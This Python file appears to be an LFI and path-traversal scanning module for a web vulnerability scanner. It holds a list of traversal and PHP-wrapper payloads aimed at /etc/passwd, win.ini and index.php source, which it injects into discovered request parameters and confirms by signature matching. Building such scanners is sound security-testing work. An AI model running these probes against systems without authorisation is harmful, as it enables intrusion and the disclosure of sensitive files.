import re
from concurrent.futures import ThreadPoolExecutor, as_completed

from webbuddy.sdk import Finding, Module, Option, http, inject

MAX_POSITIONS = 60

# (payload, compiled signature, label)
PROBES = [
    ("../../../../../../../../etc/passwd",              re.compile(r"root:.*?:0:0:"),                 "Linux /etc/passwd (relative traversal)"),
    ("/etc/passwd",                                       re.compile(r"root:.*?:0:0:"),                 "Linux /etc/passwd (absolute path)"),
    ("....//....//....//....//....//etc/passwd",         re.compile(r"root:.*?:0:0:"),                 "Linux /etc/passwd (filter-bypass doubling)"),
    ("..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",       re.compile(r"root:.*?:0:0:"),                 "Linux /etc/passwd (URL-encoded traversal)"),
    ("/etc/passwd%00",                                    re.compile(r"root:.*?:0:0:"),                 "Linux /etc/passwd (null-byte truncation)"),
    ("../../../../../../../../windows/win.ini",          re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.I), "Windows win.ini (relative traversal)"),
    ("..\\..\\..\\..\\..\\..\\windows\\win.ini",          re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.I), "Windows win.ini (backslash traversal)"),
    ("C:\\Windows\\win.ini",                              re.compile(r"\[fonts\]|\[extensions\]|for 16-bit app support", re.I), "Windows win.ini (absolute path)"),
    ("php://filter/convert.base64-encode/resource=index.php", re.compile(r"PD9waHAg|PD9waHA[hgi]"),    "PHP source disclosure (php://filter wrapper)"),
    ("data://text/plain;base64,V0VCQlVERFlQUk9CRQ==",   re.compile(r"WEBBUDDYPROBE"),                  "PHP data:// wrapper execution"),
]


@Module(dependencies=["parameter-discovery"],
        description="Injects path-traversal/LFI payloads into query/body/header positions and confirms via file-content signatures",
        options=[Option("target", "Test only this URL, bypassing discovered parameters"),
                Option("file", "File of URLs to test, one per line")])
def LfiCheck(target, context):
    Positions = inject.PositionsFor(context, ParameterUrls(context, target))[:MAX_POSITIONS]
    if not Positions:
        return []

    Findings, Seen = [], set()
    with ThreadPoolExecutor(max_workers=min(context.concurrency, 30)) as Pool:
        Futures = {Pool.submit(CheckPosition, Position, context.rate): Position for Position in Positions}
        for Future in as_completed(Futures):
            Position = Futures[Future]
            Method, Url = Position.Base()
            Key = (Url.split("?")[0], Position.label)
            if Key in Seen:
                continue
            try:
                Hit = Future.result()
            except Exception:
                continue
            if Hit:
                Seen.add(Key)
                Findings.append(Finding(
                    f"Local File Inclusion: {Position.label}", Url, severity="critical",
                    module="lfi-check", evidence=f"{Hit}. Response matched file-content signature."))
    return Findings


def CheckPosition(position, rate):
    for Payload, Signature, Label in PROBES:
        Response = position.Send(http, Payload, timeout=8, rate=rate)
        if Response.status and Signature.search(Response.text):
            return Label
    return None


def ParameterUrls(context, host):
    Seen, Out = set(), []
    Urls = context.Assets(kind="parameter", source=host) \
        + [Link for Link in context.Assets(kind="url", source=host) if "?" in Link]
    if "?" in host:
        Urls.append(host)
    for Link in Urls:
        if Link not in Seen:
            Seen.add(Link)
            Out.append(Link)
    return Out
